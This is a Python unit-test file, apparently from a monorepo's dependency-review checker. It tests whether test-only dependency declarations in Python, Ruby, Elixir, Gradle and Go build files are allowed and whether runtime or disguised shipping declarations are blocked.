    PROJECT = "code/packages/python/a/pyproject.toml"

    def project(self, body: str) -> dict[str, str]:
        return {self.PROJECT: '[project]\nname = "a"\n' + body}

    def test_test_extras_and_groups_are_allowed(self) -> None:
        for body in (
            '[project.optional-dependencies]\ndev = ["oracle"]\n',
            '[project.optional-dependencies]\ntest = ["oracle"]\n',
            (
                '[dependency-groups]\ntests = ["oracle"]\n'
                'dev = [{ include-group = "tests" }]\n'
            ),
        ):
            with self.subTest(body=body):
                self.assert_passes(self.project(body), records=("oracle",))

    def test_shipping_declarations_are_blocked(self) -> None:
        for body in (
            'dependencies = ["oracle"]\n',
            '[build-system]\nrequires = ["oracle"]\n',
            '[project.optional-dependencies]\nimages = ["oracle"]\n',
            '[dependency-groups]\nrelease = ["oracle"]\n',
            (
                '[dependency-groups]\ntest = ["oracle"]\n'
                'release = [{ include-group = "test" }]\n'
            ),
        ):
            with self.subTest(body=body):
                self.assert_blocks(self.project(body), "explicit review")

    def test_a_requested_test_extra_of_a_local_project_ships(self) -> None:
        for requirement in ("b[test]", "B[Test,other]"):
            with self.subTest(requirement=requirement):
                files = self.project(
                    f'dependencies = ["{requirement}"]\n'
                    '[tool.uv.sources]\nb = { path = "../b" }\n'
                )
                files["code/packages/python/b/pyproject.toml"] = (
                    '[project]\nname = "b"\n'
                    '[project.optional-dependencies]\ntest = ["oracle"]\n'
                )
                self.assert_blocks(files, "explicit review")


class RubyScopeTests(ScopeCase):
    ecosystem = "ruby"
    GEMSPEC = "code/packages/ruby/a/a.gemspec"
    CENTRAL = "code/specs/data/third-party-dependencies/ruby/Gemfile"

    def gemspec(self, line: str) -> dict[str, str]:
        return {
            self.GEMSPEC: f'spec.name = "a"\n{line}\n',
            self.CENTRAL: 'gem "oracle", "~> 1.0"\n',
        }

    def test_a_development_dependency_is_allowed(self) -> None:
        files = self.gemspec('spec.add_development_dependency "oracle"')
        self.assert_passes(files, records=("oracle",))

    def test_runtime_and_gemfile_declarations_are_blocked(self) -> None:
        for line in (
            'spec.add_dependency "oracle"',
            'spec.add_runtime_dependency "oracle"',
            'spec.add_development_dependency "x"; spec.add_dependency "oracle"',
        ):
            with self.subTest(line=line):
                files = self.gemspec(line)
                files["code/packages/ruby/a/Gemfile"] = 'gem "oracle"\n'
                self.assert_blocks(files, "explicit review")

    def test_a_gem_only_the_central_pin_file_lists_is_blocked(self) -> None:
        self.assert_blocks(self.gemspec(""), "explicit review")


class ElixirScopeTests(ScopeCase):
    ecosystem = "elixir"

    def mix(self, options: str) -> dict[str, str]:
        return {
            "code/packages/elixir/a/mix.exs": "def project, do: [app: :a]\n"
            f'defp deps, do: [{{:oracle, "~> 1.0"{options}}}]\n'
        }

    def test_test_and_dev_only_dependencies_are_allowed(self) -> None:
        for options in (
            ", only: :test",
            ", only: [:dev, :test], runtime: false",
            ", [only: :test]",
        ):
            with self.subTest(options=options):
                self.assert_passes(self.mix(options), records=("oracle",))

    def test_anything_else_is_blocked(self) -> None:
        for options in (
            "",
            ", only: :prod",
            ", only: [:test, :prod]",
            ", only: @envs",
            ", only: :test_and_prod",
            ', hex: "only: :test"',
            ', git: "x only: :test, y"',
            ", only: :test, only: :prod",
        ):
            with self.subTest(options=options):
                self.assert_blocks(self.mix(options), "explicit review")


class MavenScopeTests(ScopeCase):
    ecosystem = "maven"
    BUILD = "code/packages/kotlin/a/build.gradle.kts"
    ORACLE = "org.example:oracle"

    def build(self, body: str) -> dict[str, str]:
        return {self.BUILD: body}

    def block(self, configuration: str) -> str:
        return f'dependencies {{\n    {configuration}("org.example:oracle:1.0")\n}}\n'

    def test_test_configurations_are_allowed(self) -> None:
        for configuration in (
            "testImplementation",
            "testCompileOnly",
            "testRuntimeOnly",
            "testAnnotationProcessor",
        ):
            with self.subTest(configuration=configuration):
                self.assert_passes(
                    self.build(self.block(configuration)), records=(self.ORACLE,)
                )

    def test_other_configurations_are_blocked(self) -> None:
        for configuration in (
            "implementation",
            "api",
            "runtimeOnly",
            "annotationProcessor",
            "testFixturesImplementation",
        ):
            with self.subTest(configuration=configuration):
                self.assert_blocks(
                    self.build(self.block(configuration)), "explicit review"
                )

    def test_a_script_that_could_widen_the_test_classpath_is_not_exempt(self) -> None:
        for extra in (
            'sourceSets { main { java.srcDir("src/test/java") } }\n',
            'configurations["implementation"].extendsFrom(x)\n',
        ):
            with self.subTest(extra=extra):
                body = self.block("testImplementation") + extra
                self.assert_blocks(self.build(body), "explicit review")

    def test_a_catalog_library_follows_how_it_is_used(self) -> None:
        catalog = "code/packages/kotlin/a/gradle/libs.versions.toml"
        files = {
            catalog: '[libraries]\noracle = "org.example:oracle:1.0"\n',
            self.BUILD: "dependencies {\n    testImplementation(libs.oracle)\n}\n",
        }
        self.assert_passes(files, records=(self.ORACLE,))
        files[self.BUILD] = "dependencies {\n    implementation(libs.oracle)\n}\n"
        self.assert_blocks(files, "explicit review")
        files[self.BUILD] = ""
        self.assert_blocks(files, "explicit review")

    def test_a_bundle_used_by_tests_then_main_is_blocked(self) -> None:
        files = {
            "code/packages/kotlin/a/gradle/libs.versions.toml": "[libraries]\n"
            'oracle = "org.example:oracle:1.0"\n[bundles]\nb = ["oracle"]\n',
            self.BUILD: "dependencies {\n    testImplementation(libs.bundles.b)\n"
            "    implementation(libs.bundles.b)\n}\n",
        }
        self.assert_blocks(files, "explicit review")


class UnchangedEcosystemTests(ScopeCase):
    ecosystem = "go"

    def test_go_has_no_test_scope(self) -> None:
        files = {
            "code/packages/go/a/go.mod": "module a\n\nrequire example.com/x v1.0.0\n",
            "code/packages/go/a/a_test.go": 'package a\nimport _ "example.com/x"\n',
        }
        self.assert_blocks(files, "explicit review")


if __name__ == "__main__":
    unittest.main()
